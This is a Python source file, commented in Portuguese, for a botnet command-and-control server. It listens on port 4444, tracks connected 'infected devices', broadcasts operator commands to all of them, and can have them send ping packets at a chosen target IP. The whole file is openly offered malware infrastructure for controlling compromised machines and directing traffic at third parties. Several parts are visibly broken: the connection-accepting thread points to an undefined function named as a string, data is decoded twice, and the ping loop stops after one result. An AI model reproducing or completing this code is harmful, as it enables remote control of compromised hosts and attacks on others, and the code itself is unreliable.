# Envia os comandos aos dispositivos infectados

import socket
import threading
from icmplib import ping
from agent import scanNetwork
from concurrent.futures import ThreadPoolExecutor

#lista de conexões e endereços
conexoes = []
enderecos = []

def handleClient(conn, addr):
    print(f"Conexão recebida de {addr[0]}:{addr[1]}")
    conexoes.append(conn)
    enderecos.append(addr)

    try:
        while True:
            data = conn.recv(1024).decode()
            if not data:
                break
            print(f"Recebido de {addr[0]}:{addr[1]}: {data.decode()}")
    except:
        print(f"Erro na conexão com {addr[0]}:{addr[1]}")
    finally:
        conn.close()
        conexoes.remove(conn)
        enderecos.remove(addr)
        print(f"Conexão encerrada de {addr[0]}:{addr[1]}")

def main():
    host = '0.0.0.0'
    port = 4444
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((host, port))
    server.listen(9)

    print(f"Servidor de comando e controle iniciado em {host}:{port}")

    #Thread para aceitar conexões
    threading.Thread(target="aceitarConexoes", args=(server,)).start()

    while True:
        comando = input("Digite o comando para enviar aos dispositivos infectados: ")
        if comando.lower() == "sair":
            break
        if comando.lower() == "listar":
            print("Dispositivos conectados:")
            for i, addr in enumerate(enderecos):
                print(f"{i+1}. {addr[0]}:{addr[1]}")
        if comando.lower() == "limpar":
            conexoes.clear()
            enderecos.clear()
            print("Lista de dispositivos conectados limpa.")
        if comando.lower() == "ping":
            alvo = input("Digite o endereço IP do dispositivo para enviar ping: ")
            scanNetwork(alvo)
            count = int(input("Digite o número de pacotes de ping a serem enviados: "))
            interval = float(input("Digite o intervalo entre os pacotes de ping (em segundos): "))
            timeout = float(input("Digite o tempo limite para cada pacote de ping (em segundos): "))
            
            with ThreadPoolExecutor() as executor:
                futures = []
                for addr in enderecos:
                    future = executor.submit(ping, alvo, count=count, interval=interval, source=addr[0], timeout=timeout)
                    futures.append(future)

                for future in futures:
                    try:
                        resposta = future.result()
                        print(f"Ping para {alvo}: {resposta.packets_received}/{resposta.packets_sent} pacotes recebidos, tempo médio de resposta: {resposta.avg_rtt} ms")
                    except:
                        print(f"Erro ao enviar ping para {alvo}")
                    break
        for conn in conexoes:
            try:
                conn.send(comando.encode())
            except:
                print(f"Erro ao enviar comando para {enderecos[conexoes.index(conn)][0]}:{enderecos[conexoes.index(conn)][1]}")

